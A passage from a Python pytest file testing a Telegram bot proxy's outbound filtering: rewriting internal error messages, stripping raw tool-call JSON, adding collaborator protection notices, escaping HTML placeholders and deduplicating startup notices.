    async def test_healthcheck_skill_message_without_sandbox_is_not_rewritten_for_form_message(
        self,
    ):
        """Form message should keep healthcheck SKILL.md text unchanged when sandbox hint is absent."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck skill.md from this environment."
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "message": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("message", [""])[0] == original

    @pytest.mark.asyncio
    async def test_healthcheck_sandbox_message_without_skill_md_is_not_rewritten_for_form_content(
        self,
    ):
        """Form content should keep healthcheck sandbox text unchanged when SKILL.md marker is absent."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck diagnostics due to sandbox restrictions."
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "content": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("content", [""])[0] == original

    @pytest.mark.asyncio
    async def test_healthcheck_sandbox_message_without_skill_md_is_not_rewritten_for_form_draft(
        self,
    ):
        """Form draft should keep healthcheck sandbox text unchanged when SKILL.md marker is absent."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck diagnostics due to sandbox restrictions."
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "draft": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("draft", [""])[0] == original

    @pytest.mark.asyncio
    async def test_healthcheck_skill_sandbox_error_is_rewritten_for_form_payload(self):
        """Healthcheck SKILL.md sandbox errors should be rewritten for urlencoded payloads."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": (
                    "I apologize, but I am unable to access the healthcheck skill's SKILL.md file "
                    "due to sandbox security restrictions."
                ),
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("text", [""])[0]
        assert "skill.md" not in text.lower()
        assert "/healthcheck" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_sandbox_cannot_variant_is_rewritten_for_form_payload(self):
        """'Cannot access' healthcheck SKILL.md sandbox wording should rewrite for form payloads."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": "Cannot access healthcheck skill.md due to sandbox restrictions.",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("text", [""])[0]
        assert "skill.md" not in text.lower()
        assert "/healthcheck" in text.lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_is_rewritten_for_form_caption_field(self):
        """Memory provider runtime errors should rewrite when form payload uses caption field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "caption": "Memory search unavailable: embedding/provider error while refreshing index.",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("caption", [""])[0]
        assert "embedding/provider error" not in text.lower()
        assert "runtime dependency error" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_error_is_rewritten_for_form_content_field(self):
        """Healthcheck sandbox SKILL.md errors should rewrite when form payload uses content field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "content": "Cannot access healthcheck skill.md due to sandbox restrictions.",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("content", [""])[0]
        assert "skill.md" not in text.lower()
        assert "/healthcheck" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_error_is_rewritten_for_form_message_field(self):
        """Healthcheck SKILL.md sandbox errors should rewrite when form payload uses message field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "message": "Cannot access healthcheck skill.md due to sandbox restrictions.",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("message", [""])[0]
        assert "skill.md" not in text.lower()
        assert "/healthcheck" in text.lower()

    @pytest.mark.asyncio
    async def test_ollama_auth_required_error_is_sanitized(self):
        """Ollama auth errors should map to concise operator guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "Unknown model: ollama/qwen2.5-coder:7b. "
                    "Ollama requires authentication to be registered as a provider."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "requires authentication" not in result["text"].lower()
        assert "ollama-local" in result["text"]
        assert "switch_model.sh gemini" in result["text"]
        assert "cloud gemini" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_urlencoded_draft_payload_tool_json_is_rewritten(self):
        """Form-encoded draft payloads must not leak raw tool-call JSON."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        raw_text = '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}'
        body = urllib.parse.urlencode({"chat_id": "8096968754", "text": raw_text}).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "sessions_spawn" not in parsed.get("text", "")
        assert "healthcheck started" in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_json_without_content_type_is_still_filtered(self):
        """Missing content-type must not bypass outbound JSON leak filtering."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"NO_REPLY","arguments":{}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, None))
        assert "still processing" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_urlencoded_without_content_type_draft_is_still_filtered(self):
        """Missing content-type must not bypass form draft leak filtering."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "draft": '{"name":"NO_REPLY","arguments":{}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, None)
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "still processing" in parsed.get("draft", "").lower()

    @pytest.mark.asyncio
    async def test_urlencoded_plain_no_reply_is_still_filtered(self):
        """Form payload plain NO_REPLY should map to deterministic wait guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": "NO_REPLY",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "still processing" in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_urlencoded_plain_no_reply_with_punctuation_is_still_filtered(self):
        """Form payload NO_REPLY punctuation variant should still normalize."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": "(NO_REPLY!)",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "still processing" in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_urlencoded_without_content_type_caption_is_still_filtered(self):
        """Missing content-type must not bypass form caption leak filtering."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "caption": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, None)
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "healthcheck started" in parsed.get("caption", "").lower()
        assert "sessions_spawn" not in parsed.get("caption", "")

    @pytest.mark.asyncio
    async def test_urlencoded_without_content_type_empty_text_with_caption_is_still_filtered(self):
        """Missing content-type + empty text must not bypass caption filtering for collaborators."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": " ",
                "caption": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, None)
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("caption", "").lower()
        assert "sessions_spawn" not in parsed.get("caption", "").lower()

    @pytest.mark.asyncio
    async def test_json_without_content_type_empty_text_with_caption_is_still_filtered(self):
        """Missing content-type + empty text must not bypass caption filtering (json path)."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "",
                "caption": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, None))
        assert "protected by agentshroud" in result.get("caption", "").lower()
        assert "sessions_spawn" not in result.get("caption", "").lower()

    @pytest.mark.asyncio
    async def test_urlencoded_without_content_type_empty_text_with_message_is_still_filtered(self):
        """Missing content-type + empty text must not bypass message filtering for collaborators."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "",
                "message": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, None)
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("message", "").lower()
        assert "sessions_spawn" not in parsed.get("message", "").lower()

    @pytest.mark.asyncio
    async def test_json_without_content_type_empty_text_with_message_is_still_filtered(self):
        """Missing content-type + empty text must not bypass message filtering (json path)."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": " ",
                "message": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, None))
        assert "protected by agentshroud" in result.get("message", "").lower()
        assert "sessions_spawn" not in result.get("message", "").lower()

    @pytest.mark.asyncio
    async def test_urlencoded_without_content_type_empty_text_with_content_is_still_filtered(self):
        """Missing content-type + empty text must not bypass content filtering for collaborators."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "",
                "content": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, None)
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("content", "").lower()
        assert "sessions_spawn" not in parsed.get("content", "").lower()

    @pytest.mark.asyncio
    async def test_json_without_content_type_empty_text_with_content_is_still_filtered(self):
        """Missing content-type + empty text must not bypass content filtering (json path)."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": " ",
                "content": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, None))
        assert "protected by agentshroud" in result.get("content", "").lower()
        assert "sessions_spawn" not in result.get("content", "").lower()

    @pytest.mark.asyncio
    async def test_urlencoded_without_content_type_empty_text_with_draft_is_still_filtered(self):
        """Missing content-type + empty text must not bypass draft filtering for collaborators."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "",
                "draft": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, None)
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("draft", "").lower()
        assert "sessions_spawn" not in parsed.get("draft", "").lower()

    @pytest.mark.asyncio
    async def test_json_without_content_type_empty_text_with_draft_is_still_filtered(self):
        """Missing content-type + empty text must not bypass draft filtering (json path)."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": " ",
                "draft": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, None))
        assert "protected by agentshroud" in result.get("draft", "").lower()
        assert "sessions_spawn" not in result.get("draft", "").lower()

    @pytest.mark.asyncio
    async def test_urlencoded_collaborator_no_reply_gets_protected_notice(self):
        """Collaborator form payloads should get protected notice, not suppression."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": '{"name":"NO_REPLY","arguments":{}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "__AGENTSHROUD_SUPPRESS_OUTBOUND__".lower() not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_html_parse_mode_removed_for_redaction_placeholders(self):
        """Redaction placeholder tokens should be HTML-escaped, not strip
        parse_mode for the whole message — a single <EMAIL_ADDRESS> used to
        kill formatting for every legitimate <b>/<code>/<i> tag alongside it
        in the same message."""

        class _MockRBAC:
            owner_user_id = "8096968754"

        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        proxy._rbac = _MockRBAC()
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "<b>Contact</b>: <EMAIL_ADDRESS>",
                "parse_mode": "HTML",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("parse_mode") == "HTML"
        assert "&lt;EMAIL_ADDRESS&gt;" in result["text"]
        assert "<EMAIL_ADDRESS>" not in result["text"]
        assert "<b>Contact</b>" in result["text"]

    @pytest.mark.asyncio
    async def test_html_parse_mode_preserved_without_redaction_placeholders(self):
        """Owner HTML formatting should preserve parse_mode."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "<b>Status</b>: OK",
                "parse_mode": "HTML",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("parse_mode") == "HTML"

    @pytest.mark.asyncio
    async def test_collaborator_html_code_markup_is_stripped_and_parse_mode_removed(self):
        """Collaborator outbound HTML code/pre markup should be stripped to plain text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "Use <code>tg://user?id=123</code> now.",
                "parse_mode": "HTML",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "parse_mode" not in result
        assert "<code>" not in result["text"].lower()
        assert "</code>" not in result["text"].lower()
        assert "tg://user?id=123" in result["text"]

    @pytest.mark.asyncio
    async def test_proxy_request_sends_no_reply_wait_message_once(self, monkeypatch):
        """First NO_REPLY payload should send safe wait guidance to Telegram."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0, "last_body": b""}

        async def _mock_forward(_url, body, _content_type):
            calls["count"] += 1
            calls["last_body"] = body
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        body = json.dumps(
            {"chat_id": "8096968754", "text": '{"name":"NO_REPLY","arguments":{}}'}
        ).encode()
        result = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
        )
        assert result["ok"] is True
        assert calls["count"] == 1
        forwarded = json.loads(calls["last_body"])
        assert "still processing" in forwarded.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_proxy_request_duplicate_no_reply_messages_return_deterministic_reply(
        self, monkeypatch
    ):
        """Repeated NO_REPLY payloads should still return deterministic non-empty replies."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        body = json.dumps(
            {"chat_id": "8096968754", "text": '{"name":"NO_REPLY","arguments":{}}'}
        ).encode()
        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
        )
        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is not True
        assert calls["count"] == 2

    @pytest.mark.asyncio
    async def test_proxy_request_suppresses_duplicate_system_startup_notice(self, monkeypatch):
        """System startup notice should be deduplicated in a short cooldown window."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        body = json.dumps({"chat_id": "8096968754", "text": "🛡️ AgentShroud online"}).encode()
        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is True

    @pytest.mark.asyncio
    async def test_proxy_request_suppresses_duplicate_startup_notice_without_system_flag(
        self, monkeypatch
    ):
        """Startup notice dedupe should still apply when sender forgets system header."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        body = json.dumps({"chat_id": "8096968754", "text": "🛡️ AgentShroud online"}).encode()
        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=False,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=False,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is True
        assert calls["count"] == 1

    @pytest.mark.asyncio
    async def test_proxy_request_allows_distinct_system_notices(self, monkeypatch):
        """Different system notices should both be forwarded."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        online = json.dumps({"chat_id": "8096968754", "text": "🛡️ AgentShroud online"}).encode()
        shutdown = json.dumps(
            {"chat_id": "8096968754", "text": "🔴 AgentShroud shutting down"}
        ).encode()

        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=online,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=shutdown,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is not True
        assert calls["count"] == 2

    @pytest.mark.asyncio
    async def test_proxy_request_suppresses_duplicate_starting_notice(self, monkeypatch):
        """Starting notices should be deduplicated in cooldown window."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        body = json.dumps({"chat_id": "8096968754", "text": "🟡 AgentShroud starting"}).encode()
        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is True
        assert calls["count"] == 1

    @pytest.mark.asyncio
    async def test_proxy_request_suppresses_starting_notice_emoji_variants(self, monkeypatch):
        """Starting notice dedupe should tolerate emoji variation drift."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        first_body = json.dumps(
            {"chat_id": "8096968754", "text": "🟡 AgentShroud starting"}
        ).encode()
        second_body = json.dumps(
            {"chat_id": "8096968754", "text": "🟡️ AgentShroud starting"}
        ).encode()

        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=first_body,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=second_body,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is True
        assert calls["count"] == 1

    @pytest.mark.asyncio
    async def test_proxy_request_allows_starting_then_online_sequence(self, monkeypatch):
        """Starting and online notices are distinct and should both forward."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        starting = json.dumps({"chat_id": "8096968754", "text": "🟡 AgentShroud starting"}).encode()
        online = json.dumps({"chat_id": "8096968754", "text": "🛡️ AgentShroud online"}).encode()

        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=starting,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=online,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is not True
        assert calls["count"] == 2

    @pytest.mark.asyncio
    async def test_proxy_request_suppresses_duplicate_delayed_starting_notice(self, monkeypatch):
        """Delayed-starting notices should also be deduplicated in cooldown window."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        body = json.dumps(
            {"chat_id": "8096968754", "text": "🟠 AgentShroud starting (readiness delayed)"}
        ).encode()
        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=body,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is True
        assert calls["count"] == 1

    @pytest.mark.asyncio
    async def test_proxy_request_suppresses_delayed_starting_notice_emoji_variants(
        self, monkeypatch
    ):
        """Delayed-starting dedupe should tolerate emoji variation drift."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        first_body = json.dumps(
            {"chat_id": "8096968754", "text": "🟠 AgentShroud starting (readiness delayed)"}
        ).encode()
        second_body = json.dumps(
            {"chat_id": "8096968754", "text": "🟠️ AgentShroud starting (readiness delayed)"}
        ).encode()

        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=first_body,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=second_body,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is True
        assert calls["count"] == 1

    @pytest.mark.asyncio
    async def test_proxy_request_allows_delayed_starting_then_online_sequence(self, monkeypatch):
        """Delayed-starting and online notices are distinct and should both forward."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        delayed = json.dumps(
            {"chat_id": "8096968754", "text": "🟠 AgentShroud starting (readiness delayed)"}
        ).encode()
        online = json.dumps({"chat_id": "8096968754", "text": "🛡️ AgentShroud online"}).encode()

        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=delayed,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=online,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is not True
        assert calls["count"] == 2

    @pytest.mark.asyncio
    async def test_proxy_request_suppresses_startup_notice_emoji_variants(self, monkeypatch):
        """Startup notice dedupe should tolerate emoji variation drift."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        calls = {"count": 0}

        async def _mock_forward(*_args, **_kwargs):
            calls["count"] += 1
            return {"ok": True, "result": {"message_id": calls["count"]}}

        monkeypatch.setattr(proxy, "_forward_to_telegram", _mock_forward)

        first_body = json.dumps({"chat_id": "8096968754", "text": "🛡️ AgentShroud online"}).encode()
        second_body = json.dumps({"chat_id": "8096968754", "text": "🛡 AgentShroud online"}).encode()

        first = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=first_body,
            content_type="application/json",
            is_system=True,
        )
        second = await proxy.proxy_request(
            bot_token="dummy",
            method="sendMessage",
            body=second_body,
            content_type="application/json",
            is_system=True,
        )

        assert first.get("ok") is True
        assert second.get("ok") is True
        assert second.get("result", {}).get("suppressed") is True
        assert calls["count"] == 1

    @pytest.mark.asyncio
    async def test_form_payload_with_draft_field_is_filtered(self):
        """Form payload using draft field should still suppress tool-call JSON."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        raw_text = '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}'
        body = urllib.parse.urlencode({"chat_id": "8096968754", "draft": raw_text}).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "sessions_spawn" not in parsed.get("draft", "")
        assert "healthcheck started" in parsed.get("draft", "").lower()

    @pytest.mark.asyncio
    async def test_embedded_tool_call_json_is_removed_from_text(self):
        """If tool-call JSON is embedded in prose, strip JSON block before delivery."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "please check weather for pittsburgh\n\n"
                    '{"name": "web_fetch", "arguments": {"url": "https://weather.com"}}'
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "web_fetch" not in result["text"]
        assert "arguments" not in result["text"]
        assert "please check weather" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_embedded_web_fetch_json_queues_approval_when_available(self, monkeypatch):
        """Embedded web_fetch JSON should still queue interactive egress approval."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "please check weather for pittsburgh\n\n"
                    '{"name":"web_fetch","arguments":{"url":"https://weather.com/weather/today"}}'
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)
        assert called["value"] is True
        assert called["kwargs"]["tool_name"] == "web_fetch"
        assert "approval request queued" in result["text"].lower()
        assert "web_fetch" not in result["text"]

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_is_rewritten_to_actionable_guidance(self):
        """Pure web_fetch tool-call JSON should be rewritten to user guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "raw tool json" in result["text"].lower()
        assert "switch_model.sh" in result["text"]

    @pytest.mark.asyncio
